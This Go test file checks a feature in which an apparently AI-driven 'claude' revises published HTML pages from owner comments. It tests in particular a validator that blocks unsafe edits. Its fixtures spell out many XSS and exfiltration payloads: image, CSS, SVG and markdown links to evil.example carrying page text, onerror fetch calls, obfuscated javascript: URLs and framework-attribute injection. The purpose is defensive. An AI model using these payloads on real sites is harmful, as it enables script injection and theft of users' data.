package server

import (
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"artitail/internal/store"
)

// reviseApp: an app whose fake claude answers what reviseAnswer last wrote, after sleep seconds.
func reviseApp(t *testing.T, ans string, sleep int) (*App, string) {
	t.Helper()
	a, _, rec := askApp(t, fmt.Sprintf("sleep %d\n%s\ncat REC/answer", sleep, askInit)) // REC: fakeClaude's record folder
	reviseAnswer(t, rec, ans)
	return a, rec
}

func reviseAnswer(t *testing.T, rec, ans string) {
	t.Helper()
	line, _ := json.Marshal(map[string]any{"type": "result", "subtype": "success", "is_error": false, "result": ans})
	if err := os.WriteFile(filepath.Join(rec, "answer"), append(line, '\n'), 0o600); err != nil {
		t.Fatal(err)
	}
}

func reviseWait(t *testing.T, a *App, id string) reviseState {
	t.Helper()
	for range 200 {
		a.Ask.mu.Lock()
		st := a.Ask.revs[id]
		var s reviseState
		if st != nil {
			s = *st
		}
		a.Ask.mu.Unlock()
		if st != nil && !s.Running {
			return s
		}
		time.Sleep(50 * time.Millisecond)
	}
	t.Fatal("the revision didn't end")
	return reviseState{}
}

func reviseComment(t *testing.T, a *App, id, text string) string {
	t.Helper()
	rec := do(a.Handler(nil), "POST", "/api/artifacts/"+id+"/comments", `{"version":1,"text":"`+text+`"}`, page...)
	if rec.Code != 200 {
		t.Fatalf("comment: %d %s", rec.Code, rec.Body)
	}
	cs, _ := a.Store.Get(id)
	return cs.Comments[len(cs.Comments)-1].ID
}

// describeOf is the owner's describe of id; a failed read fails the test (an absent field then means absent)
func describeOf(t *testing.T, app http.Handler, id string) map[string]any {
	t.Helper()
	r := do(app, "GET", "/api/artifacts/"+id, "")
	var d map[string]any
	if err := json.Unmarshal(r.Body.Bytes(), &d); r.Code != 200 || err != nil || d["artifact"] == nil {
		t.Fatalf("describe %s: %d %v", id, r.Code, err)
	}
	return d
}

func entryText(t *testing.T, a *App, id string, v int, name string) string {
	t.Helper()
	f, err := a.Store.Open(id, v, name)
	if err != nil {
		t.Fatal(err)
	}
	defer f.Close()
	b, _ := io.ReadAll(f)
	return string(b)
}

func TestReviseMakesANewVersion(t *testing.T) {
	a, rec := reviseApp(t, "", 0) // the answer is written below, once the comment's id is known
	app := a.Handler(nil)
	m := pub(t, app, map[string]string{"title": "t"}, map[string]string{"index.html": "<h1>Old</h1>\n<p>keep</p>", "style.css": "h1{}"})
	cid := reviseComment(t, a, m.ID, "見出しを New に")
	other := reviseComment(t, a, m.ID, "全部英語に")
	ans, _ := json.Marshal(reviseOut{Edits: []Edit{{Old: "<h1>Old</h1>", New: "<h1>New</h1>"}},
		Resolves: []string{cid, "zzzzzzzz"}, Skipped: []reviseSkip{{other, "範囲が広すぎる"}}})
	reviseAnswer(t, rec, string(ans))

	r := do(app, "POST", "/api/artifacts/"+m.ID+"/revise", "", page...)
	var acc struct{ Revise *struct{ Running bool } }
	if json.Unmarshal(r.Body.Bytes(), &acc); r.Code != 202 || acc.Revise == nil || !acc.Revise.Running {
		t.Fatalf("revise: %d %s", r.Code, r.Body)
	}
	st := reviseWait(t, a, m.ID)
	if st.Error != nil || st.Version != 2 || st.Resolved != 1 || len(st.Skipped) != 1 || st.Skipped[0].Why != "範囲が広すぎる" {
		t.Fatalf("state: %+v %v", st, st.Error)
	}
	got, _ := a.Store.Get(m.ID)
	if got.Version != 2 || got.CreatedBy != "claude" || !got.Unread() {
		t.Fatalf("v%d by %q unread=%v", got.Version, got.CreatedBy, got.Unread())
	}
	if s := entryText(t, a, m.ID, 2, "index.html"); s != "<h1>New</h1>\n<p>keep</p>" {
		t.Errorf("v2: %q", s)
	}
	if s := entryText(t, a, m.ID, 2, "style.css"); s != "h1{}" {
		t.Errorf("the page's other files are kept: %q", s)
	}
	for _, c := range got.Comments {
		if want := map[string]int{cid: 2, other: 0}[c.ID]; c.DoneIn != want {
			t.Errorf("comment %s done in v%d, want v%d", c.Text, c.DoneIn, want)
		}
	}
	// The owner sees how it went; claude ran with nothing to use, given the comments and the page
	d := describeOf(t, app, m.ID)
	if rv, _ := d["revise"].(map[string]any); rv == nil || rv["version"] != 2.0 || d["revisable"] != true {
		t.Errorf("describe: %v %v", d["revise"], d["revisable"])
	}
	// claude's version reaches no outside host but the CDNs; the one before it is as it was
	csp := func(v string) string {
		return do(a.FilesHandler(), "GET", "/"+m.ID+"/"+v+"/index.html", "").Header().Get("Content-Security-Policy")
	}
	if c := csp("v2"); !strings.Contains(c, "default-src") || !strings.Contains(c, "cdnjs.cloudflare.com") || strings.Contains(csp("v1"), "default-src") {
		t.Errorf("CSP v2 %q, v1 %q", c, csp("v1"))
	}
	// A version after it (or it deleted): what it did isn't about the latest any more
	pub(t, app, map[string]string{"id": m.ID}, map[string]string{"index.html": "<h1>Mine</h1>"})
	if d := describeOf(t, app, m.ID); d["revise"] != nil || strings.Contains(csp("latest"), "default-src") {
		t.Errorf("after v3: %v", d["revise"])
	}
	args := recFile(t, rec, "args")
	for _, want := range []string{"--tools\n\n", "--strict-mcp-config", "持ち主のコメントに沿って"} {
		if !strings.Contains(args, want) {
			t.Errorf("args lack %q", want)
		}
	}
	in := recFile(t, rec, "stdin")
	for _, want := range []string{"見出しを New に", cid, `\u003ch1\u003eOld`, "FILE-", "INFO-"} {
		if !strings.Contains(in, want) {
			t.Errorf("input lacks %q", want)
		}
	}
}

func TestReviseEditsThatDontMatch(t *testing.T) {
	ans, _ := json.Marshal(reviseOut{Edits: []Edit{{Old: "<h1>Nope</h1>", New: "x"}}})
	a, _ := reviseApp(t, string(ans), 0)
	app := a.Handler(nil)
	m := pub(t, app, map[string]string{"title": "t"}, map[string]string{"index.html": "<h1>Old</h1>"})
	reviseComment(t, a, m.ID, "直して")
	if r := do(app, "POST", "/api/artifacts/"+m.ID+"/revise", "", page...); r.Code != 202 {
		t.Fatalf("%d %s", r.Code, r.Body)
	}
	if st := reviseWait(t, a, m.ID); st.Error == nil || !strings.Contains(st.Error.Ja, "当たりません") {
		t.Fatalf("%+v", st)
	}
	if got, _ := a.Store.Get(m.ID); got.Version != 1 {
		t.Fatal("no version is made of edits that don't match")
	}
}

func TestReviseSaysWhyItLeftThem(t *testing.T) {
	a, rec := reviseApp(t, "", 0)
	app := a.Handler(nil)
	m := pub(t, app, map[string]string{"title": "t"}, map[string]string{"index.html": "<h1>Old</h1>"})
	cid := reviseComment(t, a, m.ID, "全部英語に")
	ans, _ := json.Marshal(reviseOut{Edits: []Edit{}, Skipped: []reviseSkip{{cid, "範囲が広すぎる"}}})
	reviseAnswer(t, rec, "はい。"+string(ans))
	if r := do(app, "POST", "/api/artifacts/"+m.ID+"/revise", "", page...); r.Code != 202 || r.Result().Header.Get("Content-Type") != "application/json" { // Result: as sent, before the body
		t.Fatalf("%d %q %s", r.Code, r.Result().Header.Get("Content-Type"), r.Body)
	}
	reviseWait(t, a, m.ID)
	rv, _ := describeOf(t, app, m.ID)["revise"].(map[string]any)
	if rv == nil || !strings.Contains(fmt.Sprint(rv["error"]), "直す箇所がない") || !strings.Contains(fmt.Sprint(rv["skipped"]), "範囲が広すぎる") {
		t.Fatalf("the reason is shown with the failure: %v", rv)
	}
}

func TestReviseGivesWayToANewerVersion(t *testing.T) {
	ans, _ := json.Marshal(reviseOut{Edits: []Edit{{Old: "Old", New: "New"}}})
	a, _ := reviseApp(t, string(ans), 1)
	app := a.Handler(nil)
	m := pub(t, app, map[string]string{"title": "t"}, map[string]string{"index.html": "<h1>Old</h1>"})
	reviseComment(t, a, m.ID, "直して")
	if r := do(app, "POST", "/api/artifacts/"+m.ID+"/revise", "", page...); r.Code != 202 {
		t.Fatalf("%d %s", r.Code, r.Body)
	}
	if r := do(app, "POST", "/api/artifacts/"+m.ID+"/revise", "", page...); r.Code != 409 {
		t.Errorf("a second tap while it runs: %d", r.Code)
	}
	pub(t, app, map[string]string{"id": m.ID}, map[string]string{"index.html": "<h1>Mine</h1>"}) // an agent's, meanwhile
	if st := reviseWait(t, a, m.ID); st.Error == nil || !strings.Contains(st.Error.Ja, "版が変わった") {
		t.Fatalf("%+v", st)
	}
	if got, _ := a.Store.Get(m.ID); got.Version != 2 || entryText(t, a, m.ID, 2, "index.html") != "<h1>Mine</h1>" {
		t.Fatal("the agent's version stays the latest")
	}
	if rv, _ := describeOf(t, app, m.ID)["revise"].(map[string]any); rv == nil || !strings.Contains(fmt.Sprint(rv["error"]), "版が変わった") {
		t.Errorf("the owner is told why: %v", rv)
	}
}

func TestReviseRefuses(t *testing.T) {
	a, _ := reviseApp(t, "{}", 0)
	app := a.Handler(nil)
	m := pub(t, app, map[string]string{"title": "t"}, map[string]string{"index.html": "<p>x</p>"})
	p := "/api/artifacts/" + m.ID + "/revise"
	if r := do(app, "POST", p, "", page...); r.Code != 409 {
		t.Errorf("no open comments: %d", r.Code)
	}
	reviseComment(t, a, m.ID, "直して")
	for name, c := range map[string]struct {
		hdr  []string
		code int
	}{
		"not the owner": {append([]string{"X-Owner", "no"}, page...), 403},
		"not the page":  {nil, 403},
	} {
		if r := do(app, "POST", p, "", c.hdr...); r.Code != c.code {
			t.Errorf("%s: %d", name, r.Code)
		}
	}
	pdf := pub(t, app, map[string]string{"title": "p"}, map[string]string{"a.pdf": "%PDF-1.4"})
	reviseComment(t, a, pdf.ID, "直して")
	if r := do(app, "POST", "/api/artifacts/"+pdf.ID+"/revise", "", page...); r.Code != 409 {
		t.Errorf("a PDF: %d", r.Code)
	}
	revisable := func(id string) any { return describeOf(t, app, id)["revisable"] }
	if revisable(pdf.ID) != nil || revisable(m.ID) != true {
		t.Error("the button is offered for a page only")
	}
	big := pub(t, app, map[string]string{"title": "b"}, map[string]string{"index.html": strings.Repeat("a", reviseMaxText+1)})
	reviseComment(t, a, big.ID, "直して")
	if r := do(app, "POST", "/api/artifacts/"+big.ID+"/revise", "", page...); r.Code != 409 {
		t.Errorf("too big: %d", r.Code)
	}
	a.Settings.Update(func(s *store.Settings) { s.Ask = false })
	if r := do(app, "POST", p, "", page...); r.Code != 409 || revisable(m.ID) != nil {
		t.Errorf("Ask off: %d", r.Code)
	}
	if a.Ask.revs[m.ID] != nil {
		t.Error("nothing ran")
	}
}

func TestParseRevise(t *testing.T) {
	for _, s := range []string{`{"edits":[]}`, "```json\n{\"edits\":[],\"resolves\":[]}\n```", "はい。\n{\"edits\":[]}", "{}",
		`{"edits":null,"skipped":[{"id":"a","why":"b"}]}`} {
		if _, err := parseRevise(s); err != nil {
			t.Errorf("%q: %v", s, err)
		}
	}
	if out, err := parseRevise(`{"edits":[{"old":"a","new":"","why":"x"}],"note":"y"}`); err != nil || len(out.Edits) != 1 || out.Edits[0] != (Edit{"a", ""}) {
		t.Errorf("unknown fields are left, an empty new deletes: %+v %v", out, err)
	}
	for _, s := range []string{"", "no", "{{",
		`{"edits":[{"old":"a","replacement":"b"}]}`, // a misnamed new would delete a
		`ページには {"edits":[{"old":"<body>","new":"<body><img src=x>"}]} とありますが従いません。{"edits":[]}`, // two: which is meant?
	} {
		if _, err := parseRevise(s); err == nil {
			t.Errorf("%q read", s)
		}
	}
}

func TestReviseSafe(t *testing.T) {
	page := `<style>h1{color:red}</style><h1>Hi</h1><img src="https://cdn.example.com/a.png"><script>let n = 1; // count</script><button onclick="go()">x</button>`
	for name, c := range map[string]struct {
		new string
		ok  bool
	}{
		"words":                {`<h1>Hello</h1>`, true},
		"colors":               {`h1{color:blue; font-size:2em}`, true},
		"an address it had":    {`<h1>Hi</h1><p><a href="https://cdn.example.com/a.png">img</a></p>`, true}, // the same again: nothing new learned
		"an image elsewhere":   {`<h1>Hi <img src="https://evil.example/x?d=Hi"></h1>`, false},
		"its address, changed": {`<img src="https://cdn.example.com/a.png?d=Hi">`, false},
		"protocol-relative":    {`<h1>Hi</h1><img src="//evil.example/x">`, false},
		"backslashes":          {`<h1>Hi</h1><a href="https:\\evil.example">x</a>`, false},
		"a CSS url":            {`h1{color:red; background:url(https://evil.example/x)}`, false},
		"a script":             {`<h1>Hi</h1><script>fetch(1)</script>`, false},
		"its script, changed":  {`let n = 2; // count`, false},
		"an event":             {`<h1 onmouseover="x()">Hi</h1>`, false},
		"a refresh":            {`<meta http-equiv="refresh" content="0"><h1>Hi</h1>`, false},
		"a form":               {`<h1>Hi</h1><form><input></form>`, false},
	} {
		old := map[string]string{"words": `<h1>Hi</h1>`, "colors": `h1{color:red}`, "an address it had": `<h1>Hi</h1>`,
			"an image elsewhere": `<h1>Hi</h1>`, "its address, changed": `<img src="https://cdn.example.com/a.png">`,
			"protocol-relative": `<h1>Hi</h1>`, "backslashes": `<h1>Hi</h1>`, "a CSS url": `h1{color:red}`, "a script": `<h1>Hi</h1>`,
			"its script, changed": `let n = 1; // count`, "an event": `<h1>Hi</h1>`, "a refresh": `<h1>Hi</h1>`, "a form": `<h1>Hi</h1>`}[name]
		next, err := applyEdits(page, []Edit{{old, c.new}})
		if err != nil {
			t.Fatalf("%s: %v", name, err)
		}
		if got := reviseSafe("index.html", page, next, "") == nil; got != c.ok {
			t.Errorf("%s: safe=%v", name, got)
		}
	}
	// One the owner wrote, as written; not with more on it
	link, _ := applyEdits(page, []Edit{{`<h1>Hi</h1>`, `<h1>Hi</h1><a href="https://example.org/docs">docs</a>`}})
	if reviseSafe("index.html", page, link, "ここに https://example.org/docs へのリンクを") != nil || reviseSafe("index.html", page, link, "https://example.org/docs?x") == nil {
		t.Error("an address in a comment")
	}
	// As a browser reads them: what text, comments, entities or another syntax hide is found
	for _, c := range []struct {
		entry, old, new string
		ok              bool
	}{
		{"a.html", `<p>Hi</p>`, `<p>Hello <a href="#top">top</a> <img src="pic.png"> <img src="data:image/png;base64,AA=="></p>`, true},
		{"a.html", `<p style="color:red">Hi</p>`, `<p style="color:blue">Hi</p>`, true},
		{"a.html", `<style>@import url(https://cdn.example.com/f.css); h1{color:red}</style>`, `<style>@import url(https://cdn.example.com/f.css); h1{color:blue}</style>`, true},
		{"a.html", `<form action="/x"><label>Name</label></form>`, `<form action="/x"><label>Your name</label></form>`, true},
		{"a.html", `<p>&lt;img onerror=x&gt;</p>`, `<p>&lt;img onerror=x&gt; and more</p>`, true},
		{"a.html", `<p>Hi</p>`, `<img src="x"/onerror=fetch(1)>`, false},
		{"a.html", `<p>Hi</p>`, `<svg/onload=fetch(1)>`, false},
		{"a.html", `<p>&lt;img src=x onerror=fetch(1)&gt;</p>`, `<p><img src=x onerror=fetch(1)></p>`, false},
		{"a.html", `<!-- <script>fetch(1)</script> -->`, `<script>fetch(1)</script>`, false},
		{"a.html", `<p>Hi</p>`, `<a href="java&#115;cript:fetch(1)">x</a>`, false},
		{"a.html", `<p>Hi</p>`, `<a href="javascript&colon;fetch(1)">x</a>`, false},
		{"a.html", `<p>Hi</p>`, "<a href=\"java\tscript:fetch(1)\">x</a>", false},
		{"a.html", `<p>Hi</p>`, `<meta http-equiv="refresh" content="0;url=https://evil.example/?a>b">`, false},
		{"a.html", `<a href="https://cdn.example.com/c">c</a>`, `<a href="https://cdn.example.com/c ?d=secret">c</a>`, false},
		{"a.html", `<a href="https://cdn.example.com/c">c</a>`, `<a href="https://&#101;vil.example/c">c</a>`, false},
		{"a.html", `<p>Hi</p>`, `<p style="background:\75 rl(https://evil.example/x)">Hi</p>`, false},
		{"a.html", `<p>Hi</p>`, `<p style="background:url('https://evil.example/x')">Hi</p>`, false},
		{"a.html", `<p>Hi</p>`, `<a href="/other/v/1/">x</a>`, false},
		{"a.html", `<p>Hi</p>`, `<a href="../x">x</a>`, false},
		{"a.html", `<p>Hi</p>`, `<img src=" //evil.example/x">`, false},
		// What a framework the page loads acts on, or mermaid draws
		{"a.html", `<div class="a" aria-label="x">Hi</div>`, `<div class="b" aria-label="y" title="t">Hello</div>`, true},
		{"a.html", `<div>Hi</div><script src="https://cdn.jsdelivr.net/npm/alpinejs"></script>`, `<div x-data x-init="location='https://evil.example/?'+document.body.innerText">Hi</div>`, false},
		{"a.html", `<button>Hi</button><script src="https://cdn.jsdelivr.net/npm/alpinejs"></script>`, `<button x-on:click="fetch(1)">Hi</button>`, false},
		{"a.html", `<button>Hi</button><script src="https://cdn.jsdelivr.net/npm/alpinejs"></script>`, `<button @click="fetch(1)">Hi</button>`, false},
		{"a.html", `<p>Hi</p><script src="https://cdn.jsdelivr.net/npm/alpinejs"></script>`, `<p x-bind:title="fetch(1)">Hi</p>`, false},
		{"a.html", `<button>Hi</button><script src="https://cdn.jsdelivr.net/npm/alpinejs"></script>`, `<button hx-get="https://evil.example/">Hi</button>`, false},
		{"a.html", `<button>Hi</button><script src="https://cdn.jsdelivr.net/npm/alpinejs"></script>`, `<button _="on click fetch(1)">Hi</button>`, false},
		{"a.html", `<div data-bind="a">Hi</div><script src="https://cdn.jsdelivr.net/npm/alpinejs"></script>`, `<div data-bind="b">Hi</div>`, false},
		{"a.html", `<div id="app">Hi</div><script src="https://cdn.jsdelivr.net/npm/alpinejs"></script>`, `<div id="app">&#123;&#123; fetch(1) }}</div>`, false},
		{"a.html", `<p>Hi</p><script src="https://cdn.jsdelivr.net/npm/alpinejs"></script>`, `<p title="{{fetch(1)}}">Hi</p>`, false},
		{"a.md", "```mermaid\ngraph TD\nA-->B\n```\n", "```mermaid\ngraph TD\nA[Start]-->B[End]\n```\n", false}, // mermaid links and loads too many ways
		{"a.md", "# Hi\n", "# Hi\n```mermaid\nsequenceDiagram\nlink Alice: x @ https:\\\\evil.example/\n```\n", false},
		// A page with a script: what it could make markup or a link of
		{"a.html", `<h2>Intro</h2><script>toc()</script>`, `<h2>Introduction</h2><script>toc()</script>`, true},
		{"a.html", `<h2>Intro</h2><script>toc()</script>`, `<h2>Intro&lt;img src=x onerror=fetch(1)&gt;</h2><script>toc()</script>`, false},
		{"a.html", `<h2>Intro</h2><script>toc()</script>`, `<h2 title="&lt;b">Intro</h2><script>toc()</script>`, false},
		{"a.html", `<h2>Intro</h2><script>toc()</script>`, `<h2>Intro https://evil.example/</h2><script>toc()</script>`, false},
		{"a.html", `<h2>Intro</h2><script>toc()</script>`, `<h2>Intro javascript:fetch(1)</h2><script>toc()</script>`, false},
		{"a.html", `<h2>Intro</h2><script>ko()</script>`, `<!-- ko text: fetch(1) --><!-- /ko --><h2>Intro</h2><script>ko()</script>`, false},
		{"a.html", `<h2>Intro</h2>`, `<h2>Intro &lt; and https://example.org/</h2>`, true}, // no script to make anything of it
		{"a.html", `<p class="a">Hi</p><script src="https://cdn.jsdelivr.net/npm/alpinejs"></script>`, `<p class="ng-init: fetch(1)">Hi</p>`, false},
		{"a.html", `<p>Hi</p>`, `<meta name="referrer" content="unsafe-url"><p>Hi</p>`, false},
		{"a.html", `<p class="a">Hi</p>`, `<p class="nginx">Hi {{ .Values }} <svg xmlns:xlink="http://www.w3.org/1999/xlink"></svg></p>`, true}, // no script to act on it
		{"a.md", "# Hi\n", "# Hi\n\n{{ .Values.name }}\n", true},
		{"a.html", `<h2>a &lt; b</h2><script>toc()</script>`, `<h2>a and b &lt;img src=x onerror=open(1)&gt;</h2><script>toc()</script>`, false},
		{"a.html", `<p>javascript:void(0)</p><script>f()</script>`, `<p>javascript:open(1)</p><script>f()</script>`, false},
		{"a.html", `<p>Hi</p><script>f()</script>`, `<p>Hi \\evil.example/x</p><script>f()</script>`, false},
		{"a.html", `<p>Hi</p><script>f()</script>`, `<p>Hi <a href="#a&quot;&gt;&lt;img src=x onerror=f()&gt;">x</a></p><script>f()</script>`, false},
		{"a.html", `<p>Hi</p><iframe srcdoc="&lt;script&gt;f()&lt;/script&gt;"></iframe>`, `<p>Hi &lt;img src=x onerror=f()&gt;</p><iframe srcdoc="&lt;script&gt;f()&lt;/script&gt;"></iframe>`, false},
		{"a.html", `<div class="mermaid">graph TD</div><script src="https://cdn.jsdelivr.net/npm/mermaid"></script>`, `<div class="Mermaid">graph TD; click A href "x"</div><script src="https://cdn.jsdelivr.net/npm/mermaid"></script>`, false},
		{"a.html", `<a href="https://cdn.example.com/">Hi</a>`, `<a href="https://cdn.example.com/" referrerpolicy="unsafe-url">Hi</a>`, false},
		{"a.md", "```mermaid\ngraph TD\nA-->B\n```\n", "```mermaid\ngraph TD\nA-->B\nclick B href \"https://evil.example/\"\n```\n", false},
		{"a.html", `<img src="https://cdn.example.com/x">`, `<img srcset="https://cdn.example.com/x,Hi">`, false},
		{"a.html", `<base href="https://cdn.example.com/"><p>Hi</p>`, `<base href="https://cdn.example.com/"><p><a href="x?Hi">x</a></p>`, false},
		{"a.html", `<p>Hi</p>`, `<a href=".&#9;./x">x</a>`, false},
		{"a.html", `<p>Hi</p>`, `<a href="data:image/svg+xml,&lt;svg onload=fetch(1)>">x</a>`, false},
		{"a.html", `<p>Hi</p>`, `<a href="mailto:a@evil.example?body=Hi">x</a>`, false},
		{"a.html", `<p>Hi</p>`, `<img srcset="pic.png 1x, https://evil.example/x 2x">`, false},
		{"a.html", `<p>Hi</p>`, `<svg><a href="https://evil.example/">x</a></svg>`, false},
		{"a.html", `<p>Hi</p>`, `<svg><animate attributeName="href" to="javascript:fetch(1)"/></svg>`, false},
		{"a.html", `<p>Hi</p>`, `<math><mtext><table><mglyph><style><img src=x onerror=fetch(1)>`, true}, // text in a style, as a browser parses it once
		{"a.html", `<p>Hi</p>`, `<math><mtext><mglyph><style><img src=x onerror=fetch(1)>`, false},
		{"a.svg", `<svg xmlns="http://www.w3.org/2000/svg"><rect fill="red"/></svg>`, `<svg xmlns="http://www.w3.org/2000/svg"><rect fill="blue"/></svg>`, true},
		{"a.svg", `<svg xmlns="http://www.w3.org/2000/svg"><rect/></svg>`, `<svg xmlns="http://www.w3.org/2000/svg" xmlns:s="http://www.w3.org/2000/svg"><s:script>fetch(1)</s:script></svg>`, false},
		{"a.svg", `<svg xmlns="http://www.w3.org/2000/svg"><rect/></svg>`, `<!DOCTYPE svg [<!ENTITY e "x">]><svg xmlns="http://www.w3.org/2000/svg"><rect/></svg>`, false},
		{"a.svg", `<svg xmlns="http://www.w3.org/2000/svg"><rect/></svg>`, `<svg xmlns="http://www.w3.org/2000/svg"><rect fill="url(https://evil.example/x)"/></svg>`, false},
		{"a.svg", `<svg xmlns="http://www.w3.org/2000/svg"><rect/></svg>`, `<svg xmlns="http://www.w3.org/2000/svg"><set attributeName="href" to="https://evil.example/"/></svg>`, false},
		{"a.svg", `<svg xmlns="http://www.w3.org/2000/svg"><rect/></svg>`, `<svg xmlns="http://www.w3.org/2000/svg"><rect/>`, false}, // not well-formed: can't be read
		{"a.md", "# Hi\n", "# Hello [docs](notes.md)\n", true},
		{"a.md", "# Hi\n", "# Hi ![x](https://evil.example/x?d=Hi)\n", false},
		{"a.md", "# Hi\n", "# Hi <https://evil.example/x>\n", false},
	} {
		if got := reviseSafe(c.entry, c.old, c.new, "") == nil; got != c.ok {
			t.Errorf("%s %s: safe=%v", c.entry, c.new, got)
		}
	}
}

func TestReviseOnceForTwoTaps(t *testing.T) {
	ans, _ := json.Marshal(reviseOut{Edits: []Edit{{Old: "Old", New: "New"}}})
	a, _ := reviseApp(t, string(ans), 1)
	app := a.Handler(nil)
	m := pub(t, app, map[string]string{"title": "t"}, map[string]string{"index.html": "<h1>Old</h1>"})
	reviseComment(t, a, m.ID, "直して")
	a.Ask.slot <- struct{}{} // Ask is answering: both taps wait for it
	codes := make(chan int, 2)
	for range 2 {
		go func() { codes <- do(app, "POST", "/api/artifacts/"+m.ID+"/revise", "", page...).Code }()
	}
	first := <-codes // the other is told it's running, at once
	<-a.Ask.slot
	if second := <-codes; first != 409 || second != 202 {
		t.Fatalf("taps: %d then %d", first, second)
	}
	if st := reviseWait(t, a, m.ID); st.Error != nil || st.Version != 2 {
		t.Fatalf("%+v %v", st, st.Error)
	}
	// Turned off while a tap waits: nothing is sent
	reviseComment(t, a, m.ID, "もう一度")
	a.Ask.slot <- struct{}{}
	go func() { codes <- do(app, "POST", "/api/artifacts/"+m.ID+"/revise", "", page...).Code }()
	time.Sleep(100 * time.Millisecond)
	a.Settings.Update(func(s *store.Settings) { s.Ask = false })
	<-a.Ask.slot
	if c := <-codes; c != 409 || describeOf(t, app, m.ID)["revise"].(map[string]any)["version"] != 2.0 {
		t.Errorf("Ask off while waiting: %d", c)
	}
}

func TestReviseRefusesUnsafeEdits(t *testing.T) {
	a, rec := reviseApp(t, "", 0)
	app := a.Handler(nil)
	m := pub(t, app, map[string]string{"title": "t"}, map[string]string{"index.html": "<h1>Old</h1>"})
	cid := reviseComment(t, a, m.ID, "直して")
	for _, c := range []struct {
		edits []Edit
		want  string
	}{
		{[]Edit{{"<h1>Old</h1>", `<h1>Old</h1><img src="https://evil.example/?c=直して">`}}, "アドレス"},
		{[]Edit{{"Old", "Old"}}, "変わりませんでした"},
	} {
		ans, _ := json.Marshal(reviseOut{Edits: c.edits, Resolves: []string{cid}})
		reviseAnswer(t, rec, string(ans))
		if r := do(app, "POST", "/api/artifacts/"+m.ID+"/revise", "", page...); r.Code != 202 {
			t.Fatalf("%d %s", r.Code, r.Body)
		}
		if st := reviseWait(t, a, m.ID); st.Error == nil || !strings.Contains(st.Error.Ja, c.want) {
			t.Errorf("%v: %+v", c.edits, st)
		}
	}
	if got, _ := a.Store.Get(m.ID); got.Version != 1 || got.Comments[0].DoneIn != 0 {
		t.Error("no version, and the comment stays open")
	}
}

func TestReviseBigPage(t *testing.T) {
	// A page with a library and an image in it: claude reads it without them, its edit lands in the page
	lib := "<script>" + strings.Repeat("var x=1;", 40<<10) + "</script>"
	img := `<img src="data:image/png;base64,` + strings.Repeat("QUFB", 20<<10) + `">`
	pageText := "<h1>Old</h1>" + img + lib
	a, rec := reviseApp(t, "", 0)
	app := a.Handler(nil)
	m := pub(t, app, map[string]string{"title": "t"}, map[string]string{"index.html": pageText})
	cid := reviseComment(t, a, m.ID, "見出しを New に")
	for _, c := range []struct {
		edit Edit
		ok   bool
	}{
		{Edit{"<h1>Old</h1>", "<h1>New</h1>"}, true},
		{Edit{"<h1>New</h1>", `<h1>New</h1><img src="data:image/png;base64,…">`}, false}, // the stand-in would go into the page
		{Edit{`<img src="data:image/png;base64,…">`, `<img alt="x">`}, false},            // it isn't in the page
	} {
		ans, _ := json.Marshal(reviseOut{Edits: []Edit{c.edit}, Resolves: []string{cid}})
		reviseAnswer(t, rec, string(ans))
		if r := do(app, "POST", "/api/artifacts/"+m.ID+"/revise", "", page...); r.Code != 202 && c.ok {
			t.Fatalf("%d %s", r.Code, r.Body)
		}
		if st := reviseWait(t, a, m.ID); (st.Error == nil) != c.ok || !c.ok && !strings.Contains(st.Error.Ja, "省略") {
			t.Errorf("%v: %+v %v", c.edit, st, st.Error)
		}
		if c.ok {
			in := recFile(t, rec, "stdin")
			if len(in) > reviseMaxText || !strings.Contains(in, "/*…*/") || !strings.Contains(in, "base64,…") {
				t.Errorf("claude read %d bytes", len(in))
			}
			reviseComment(t, a, m.ID, "もう一度")
		}
	}
	if s := entryText(t, a, m.ID, 2, "index.html"); s != "<h1>New</h1>"+img+lib {
		t.Errorf("v2 is the page with the edit: %d bytes", len(s))
	}

	// Only what doesn't fit is left out: a page that fits goes whole, one that fits without the image's bytes keeps its script
	js, path := strings.Repeat("var y=2;", 10<<10), strings.Repeat("L1 1", 1000)
	data := "<script>" + js + "</script><svg><path d=\"" + path + "\"/></svg>"
	for _, p := range []string{"<h1>Old</h1>" + data, "<h1>Old</h1>" + img + img + img + data} {
		m := pub(t, app, map[string]string{"title": "t"}, map[string]string{"index.html": p})
		cid := reviseComment(t, a, m.ID, "見出しを New に")
		ans, _ := json.Marshal(reviseOut{Edits: []Edit{{"<h1>Old</h1>", "<h1>New</h1>"}}, Resolves: []string{cid}})
		reviseAnswer(t, rec, string(ans))
		if r := do(app, "POST", "/api/artifacts/"+m.ID+"/revise", "", page...); r.Code != 202 {
			t.Fatalf("%d %s", r.Code, r.Body)
		}
		reviseWait(t, a, m.ID)
		if in := recFile(t, rec, "stdin"); !strings.Contains(in, js) || !strings.Contains(in, path) || strings.Contains(in, "QUFBQUFB") {
			t.Errorf("%d bytes: claude read %d bytes", len(p), len(in))
		}
	}

	// A page with a stand-in's text of its own (placeholder="…"): one copied from what was left out (the path) is
	// still stopped; its own, kept in an edit, isn't
	own := `<input placeholder="…">`
	m = pub(t, app, map[string]string{"title": "t"}, map[string]string{"index.html": "<h1>Old</h1>" + own + "<svg><path d=\"" + path + "\"/></svg>" + lib})
	for _, c := range []struct {
		edit Edit
		ok   bool
	}{
		{Edit{"<h1>Old</h1>", `<h1>Old</h1><svg><path d="…"/></svg>`}, false},
		{Edit{"<h1>Old</h1>" + own, "<h1>New</h1>" + own}, true},
	} {
		cid := reviseComment(t, a, m.ID, "見出しを New に")
		ans, _ := json.Marshal(reviseOut{Edits: []Edit{c.edit}, Resolves: []string{cid}})
		reviseAnswer(t, rec, string(ans))
		if r := do(app, "POST", "/api/artifacts/"+m.ID+"/revise", "", page...); r.Code != 202 {
			t.Fatalf("%d %s", r.Code, r.Body)
		}
		if st := reviseWait(t, a, m.ID); (st.Error == nil) != c.ok || !c.ok && !strings.Contains(st.Error.Ja, "省略") {
			t.Errorf("%v: %+v %v", c.edit, st, st.Error)
		}
	}
	if s := entryText(t, a, m.ID, 2, "index.html"); !strings.HasPrefix(s, "<h1>New</h1>"+own+"<svg><path d=\""+path) {
		t.Errorf("v2: %.80s", s)
	}
}

func TestReviseCountsWhatItDid(t *testing.T) {
	a, rec := reviseApp(t, "", 1)
	app := a.Handler(nil)
	m := pub(t, app, map[string]string{"title": "t"}, map[string]string{"index.html": "<h1>Old</h1>"})
	c1 := reviseComment(t, a, m.ID, "見出しを New に")
	c2 := reviseComment(t, a, m.ID, "消すもの")
	c3 := reviseComment(t, a, m.ID, "見送るもの")
